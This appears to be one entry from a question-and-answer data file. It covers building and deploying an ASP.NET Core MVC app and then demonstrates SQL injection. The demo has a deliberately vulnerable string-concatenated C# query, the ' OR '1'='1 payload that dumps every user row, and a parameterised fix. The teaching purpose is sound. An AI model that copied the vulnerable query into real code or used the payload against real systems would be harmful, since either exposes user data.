  "ans": "Procedure:\n1. dotnet new mvc -n CollegeApp creates the project.\n2. dotnet restore pulls NuGet packages; dotnet build compiles to bin/Debug.\n3. dotnet run starts Kestrel on localhost:5000 (or F5 in Visual Studio).\n4. dotnet test runs the test project.\n5. dotnet publish -c Release -o ./publish produces the deployable output: dll, Views, wwwroot, appsettings.\n6. Copy it to the server; install the ASP.NET Core Hosting Bundle for IIS (or publish --self-contained), create the site with ANCM, reverse-proxy Nginx to Kestrel, or build a Docker image.\n7. Set ASPNETCORE_ENVIRONMENT=Production and connection strings as environment variables, apply EF migrations, enable HTTPS, then smoke-test.\n\nSQL injection demo:\nstring sql = \"SELECT * FROM Users WHERE Name='\" + txtName.Text + \"'\";\n// attacker enters:  ' OR '1'='1\nThe query becomes SELECT * FROM Users WHERE Name='' OR '1'='1', which returns every row, so the page lists all users.\nFixed: var cmd = new SqlCommand(\"SELECT * FROM Users WHERE Name=@n\", con); cmd.Parameters.AddWithValue(\"@n\", txtName.Text);\nThe input is now data, never SQL."
 }
];
